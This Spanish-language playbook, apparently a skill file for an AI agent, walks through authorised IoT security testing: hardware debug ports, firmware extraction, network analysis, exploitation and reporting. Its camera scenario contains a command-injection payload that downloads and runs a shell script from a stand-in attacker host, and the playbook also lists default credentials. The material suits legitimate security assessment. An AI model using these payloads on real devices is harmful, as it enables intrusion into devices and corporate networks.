---
name: realizacion-evaluacion-seguridad-iot
description: 'Realiza evaluaciones integrales de seguridad de dispositivos IoT y sus
  ecosistemas probando interfaces de hardware, firmware, comunicaciones de red, API
  en la nube y aplicaciones móviles complementarias. El evaluador utiliza extracción
  y análisis de firmware, depuración de hardware mediante UART y JTAG, análisis de
  protocolos de red y explotación en tiempo de ejecución para identificar vulnerabilidades
  en todas las capas de la pila IoT. Se activa para solicitudes que impliquen pruebas
  de seguridad IoT, evaluación de dispositivos integrados, análisis de seguridad de
  firmware o pruebas de penetración de dispositivos inteligentes.

  '
domain: cybersecurity
subdomain: penetration-testing
tags:
- seguridad-IoT
- analisis-de-firmware
- sistemas-embebidos
- hacking-de-hardware
- UART-JTAG
nist_csf:
- ID.RA-01
- ID.RA-06
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1078.004
---
# Realización de Evaluación de Seguridad en IoT

## Cuándo Usar

- Evaluar la seguridad de dispositivos IoT antes de su despliegue en entornos empresariales o de infraestructura crítica
- Evaluar productos IoT de consumo en busca de vulnerabilidades de seguridad como parte de una revisión o certificación de seguridad de producto
- Probar dispositivos IoT industriales (IIoT) en busca de vulnerabilidades que puedan afectar entornos de tecnología operativa (OT)
- Analizar firmware en busca de puertas traseras, credenciales codificadas y vulnerabilidades conocidas en componentes integrados
- Evaluar la seguridad del ecosistema IoT completo, incluyendo dispositivo, backend en la nube y aplicación móvil complementaria

**No usar** contra dispositivos IoT sin autorización por escrito, para modificar el firmware en dispositivos que no te pertenezcan, ni contra dispositivos médicos o sistemas críticos para la seguridad sin autorización específica de pruebas de dispositivos médicos y protocolos de seguridad.

## Requisitos Previos

- Acceso físico al/los dispositivo(s) IoT objetivo para análisis y pruebas de hardware
- Herramientas de hardware: adaptador USB a UART (FTDI), Bus Pirate, analizador lógico, depurador JTAG (Segger J-Link), programador flash SPI (CH341A)
- Herramientas de análisis de firmware: Binwalk, Firmwalker, Firmware Analysis Toolkit (FAT), Ghidra, QEMU para emulación
- Análisis de red: Wireshark, tcpdump, herramientas Bluetooth (Ubertooth, nRF Connect), herramientas Zigbee (KillerBee)
- Equipo de soldadura para acceder a puntos de depuración de hardware si es necesario

## Flujo de Trabajo

### Paso 1: Reconocimiento del Dispositivo y Análisis de Hardware

Examina el dispositivo físico e identifica las superficies de ataque:

- **Inspección externa**: Documenta todas las interfaces físicas (USB, Ethernet, puertos serie, ranuras para tarjetas SD), etiquetas, FCC ID y números de modelo
- **Búsqueda de FCC ID**: Consulta la base de datos de la FCC (`fcc.gov/oet/ea/fccid`) utilizando el FCC ID para encontrar fotos internas, esquemas e información de radiofrecuencia
- **Análisis de PCB**: Abre la carcasa del dispositivo y fotografía la PCB. Identifica:
  - Procesador principal/SoC (lee las marcas y busca la hoja de datos)
  - Chips de memoria flash (SPI NOR, NAND, eMMC)
  - Encabezados de depuración y puntos de prueba
  - Pines UART/JTAG/SWD (busca encabezados de 4 o 10 pines, o pads sin poblar)
- **Identificación de UART**: Usa un multímetro para identificar los pines UART (TX, RX, GND, VCC). Conecta un adaptador USB a UART e intenta acceder a la consola serie a velocidades de baudios comunes (9600, 38400, 57600, 115200)
- **Identificación de JTAG**: Usa JTAGulator o sondeo manual para identificar los pines JTAG (TCK, TMS, TDI, TDO, TRST). Conecta el depurador JTAG para acceso a memoria y depuración.

### Paso 2: Extracción y Análisis de Firmware

Extrae y analiza el firmware del dispositivo:

- **Métodos de adquisición de firmware**:
  - Descargar del sitio web del fabricante o del servidor de actualizaciones
  - Extraer de la memoria flash usando un programador SPI: conectar CH341A a la flash SPI y leer con `flashrom -p ch341a_spi -r firmware.bin`
  - Capturar actualizaciones inalámbricas (OTA) mediante interceptación de red
  - Extraer desde la consola del gestor de arranque UART (U-Boot: volcado de memoria `md.b`)
- **Desempaquetado de firmware**: `binwalk -e firmware.bin` para extraer el sistema de archivos, el kernel y los componentes del gestor de arranque
- **Análisis del sistema de archivos**:
  - Buscar credenciales: `grep -rn "password\|passwd\|secret\|key" squashfs-root/`
  - Examinar `/etc/shadow` en busca de hashes de contraseñas
  - Revisar scripts de inicio en `/etc/init.d/` en busca de configuraciones inseguras de servicios
  - Identificar configuraciones del servidor web y scripts CGI en busca de vulnerabilidades en la interfaz web
  - Usar Firmwalker: `./firmwalker.sh squashfs-root/` para descubrimiento automatizado de datos sensibles
- **Análisis de binarios**: Usar Ghidra para aplicar ingeniería inversa a binarios clave (servidor web, demonio de administración, módulos de autenticación) en busca de credenciales codificadas, inyección de comandos y desbordamientos de búfer
- **Escaneo de vulnerabilidades conocidas**: Extraer versiones de software y cruzarlas con bases de datos de CVE. Usar `firmware-analysis-toolkit` para escaneo automatizado de CVE.

### Paso 3: Análisis de Comunicaciones de Red

Analiza todo el tráfico de red desde el dispositivo IoT:

- **Captura de tráfico**: Conecta el dispositivo a una red con duplicación de tráfico (puerto SPAN) o usa un puente transparente en línea. Captura todo el tráfico con Wireshark.
- **Análisis de protocolos**: Identifica todos los protocolos utilizados (HTTP, HTTPS, MQTT, CoAP, AMQP, TCP/UDP personalizados). Comprueba si hay transmisión de datos sensibles sin cifrar.
- **Análisis de TLS**: Verifica la implementación de TLS: validación de certificados, fortaleza de conjuntos de cifrado y fijación de certificados (certificate pinning). Intenta la interceptación MITM con Burp Suite.
- **Análisis de API en la nube**: Intercepta la comunicación entre el dispositivo y la nube para identificar endpoints de API, métodos de autenticación y datos transmitidos. Prueba IDOR, evasión de autenticación y exposición excesiva de datos.
- **Pruebas Bluetooth/BLE**: Usa nRF Connect o Ubertooth para enumerar servicios y características BLE. Prueba el acceso no autenticado, la transmisión de datos en texto plano y las claves de emparejamiento estáticas.
- **Pruebas Zigbee/Z-Wave**: Usa el marco KillerBee para capturar y analizar tráfico Zigbee, probar ataques de repetición y comprobar la seguridad del intercambio de claves.

### Paso 4: Emulación de Firmware y Pruebas Dinámicas

Emula el firmware para realizar pruebas dinámicas de seguridad:

- **Emulación con QEMU**: Usa FirmAE o Firmadyne para emular el firmware extraído: `python3 fat.py firmware.bin` para arrancar el firmware en un entorno emulado
- **Pruebas de interfaz web**: Accede a la interfaz web de administración del dispositivo desde el entorno emulado y prueba:
  - Credenciales predeterminadas (`admin:admin`, `root:root`, `admin:password`)
  - Inyección de comandos en parámetros de configuración
  - Evasión de autenticación mediante acceso directo a URL
  - Cross-site scripting (XSS) en todos los campos de entrada
  - CSRF en operaciones que cambian de estado
- **Pruebas de servicios**: Usa Nmap para escanear el dispositivo emulado en busca de todos los puertos abiertos y prueba cada servicio para vulnerabilidades conocidas
- **Fuzzing**: Aplica fuzzing a los servicios de red con Boofuzz o AFL para descubrir vulnerabilidades de corrupción de memoria en servicios integrados

### Paso 5: Explotación y Demostración de Impacto

Explota las vulnerabilidades identificadas para demostrar el impacto:

- **Ejecución remota de comandos**: Encadena vulnerabilidades descubiertas (inyección de comandos, desbordamiento de búfer) para lograr ejecución remota de comandos en el dispositivo
- **Extracción de credenciales**: Extrae y descifra credenciales encontradas en el firmware, volcados de memoria o capturas de red
- **Movimiento lateral**: Demuestra cómo un dispositivo IoT comprometido puede utilizarse para atacar otros dispositivos en la red
- **Persistencia**: Muestra cómo un atacante podría mantener el acceso al dispositivo a través de actualizaciones de firmware o reinicios
- **Impacto físico**: Para dispositivos IIoT, demuestra el potencial de manipulación física (modificación de lecturas de sensores, alteración de comandos de actuadores)

## Conceptos Clave

| Término | Definición |
|---------|------------|
| **UART** | Universal Asynchronous Receiver/Transmitter; interfaz de comunicación serie usada comúnmente para consolas de depuración en dispositivos integrados, que a menudo proporciona acceso a un shell root |
| **JTAG** | Joint Test Action Group; interfaz de depuración de hardware que proporciona acceso directo al procesador para lectura de memoria, depuración de código y extracción de firmware |
| **Firmware** | Software integrado en la memoria flash del dispositivo que controla su funcionamiento, generalmente compuesto por un gestor de arranque, kernel del sistema operativo y sistema de archivos raíz |
| **Binwalk** | Herramienta de análisis de firmware que identifica y extrae sistemas de archivos integrados, archivos comprimidos y componentes binarios de imágenes de firmware |
| **MQTT** | Message Queuing Telemetry Transport; protocolo ligero de publicación/suscripción usado comúnmente para la comunicación de dispositivos IoT, desplegado frecuentemente sin autenticación |
| **BLE** | Bluetooth Low Energy; protocolo inalámbrico usado por muchos dispositivos IoT para comunicación de corto alcance, susceptible a escuchas y acceso no autorizado si no se asegura adecuadamente |

## Herramientas y Sistemas

- **Binwalk**: Herramienta de extracción y análisis de firmware que identifica tipos de sistemas de archivos, formatos de compresión y datos integrados dentro de imágenes de firmware
- **Ghidra**: Marco de ingeniería inversa de código abierto de la NSA para analizar binarios de dispositivos integrados en ARM, MIPS y otras arquitecturas
- **FirmAE/Firmadyne**: Plataformas automatizadas de emulación de firmware que arrancan firmware IoT basado en Linux extraído en QEMU para pruebas dinámicas
- **Bus Pirate**: Multiherramienta de hacking de hardware compatible con protocolos UART, SPI, I2C y JTAG para interactuar con interfaces de depuración de dispositivos integrados
- **Wireshark**: Analizador de protocolos de red para capturar y analizar tráfico de red de dispositivos IoT en todas las capas del protocolo

## Escenarios Comunes

### Escenario: Evaluación de Seguridad de Cámara IP Empresarial

**Contexto**: Una empresa planea desplegar 200 cámaras IP de un único proveedor en sus oficinas. Antes del despliegue, el equipo de seguridad solicita una prueba de penetración de la cámara para identificar vulnerabilidades que podrían explotarse para acceder a la red corporativa.

**Enfoque**:
1. Abrir la cámara e identificar los pines UART en la PCB; conectar y acceder a un shell root a 115200 baudios sin contraseña
2. Extraer el firmware del chip flash SPI y analizarlo con Binwalk: descubrir Linux embebido con BusyBox, servidor web lighttpd y un demonio de administración personalizado
3. Encontrar credenciales codificadas en `/etc/shadow` (`root:$1$abc$hashedpassword`) y descifrar el hash MD5 en segundos (contraseña: `camera123`)
4. Las pruebas de la interfaz web revelan inyección de comandos en el campo de configuración del servidor NTP: `; wget http://attacker.com/shell.sh | sh`
5. El análisis de red muestra que la cámara envía flujos RTSP sin cifrar y tiene servicios ONVIF expuestos sin autenticación
6. Demostrar el pivoteo: desde la cámara comprometida, escanear la red corporativa y acceder a 3 servidores internos
7. El informe recomienda segmentación de red, coordinación con el proveedor del firmware y despliegue de las cámaras en una VLAN aislada

**Errores Comunes**:
- Enfocarse solo en la interfaz web y pasar por alto el acceso UART/JTAG que otorga un shell root sin autenticación
- No analizar el firmware en busca de credenciales codificadas que pueden ser compartidas en todas las unidades del mismo modelo
- Probar el dispositivo de forma aislada y pasar por alto los riesgos a nivel de red por desplegar dispositivos vulnerables en la red corporativa
- Ignorar la conectividad en la nube y los componentes de la aplicación móvil que pueden exponer superficies de ataque adicionales

## Formato de Salida

```
## Finding: Unauthenticated Root Shell via UART Debug Interface

**ID**: IOT-001
**Severity**: Critical (CVSS 9.0)
**Device**: ModelCam X200 IP Camera (Firmware v3.2.1)
**Interface**: UART serial console (115200 baud, 8N1)

**Description**:
The IP camera exposes a UART serial interface on the PCB that provides
direct root shell access without authentication. An attacker with physical
access to the device can connect a USB-to-UART adapter and obtain full
root access to the embedded Linux operating system.

**Proof of Concept**:
1. Opened device enclosure (4 Philips screws, no tamper detection)
2. Connected FTDI adapter to UART pins (J3 header on PCB)
3. Serial terminal at 115200 8N1: immediate root shell prompt
4. root@camera:~# id -> uid=0(root) gid=0(root)

**Additional Findings from Root Access**:
- /etc/shadow contains hardcoded root password (camera123) shared across all units
- WiFi credentials for any configured network stored in plaintext at /etc/wireless.conf
- RTSP stream accessible without authentication on port 554

**Impact**:
Physical access to any deployed camera grants root access to the network.
With 200 cameras deployed across offices, each camera becomes a potential
network entry point with root-level command execution capability.

**Remediation**:
1. Disable UART console access or require authentication in production firmware
2. Remove hardcoded credentials; use per-device unique passwords generated at manufacture
3. Encrypt stored WiFi credentials using a hardware-backed key
4. Deploy cameras on an isolated VLAN with no access to the corporate network
```
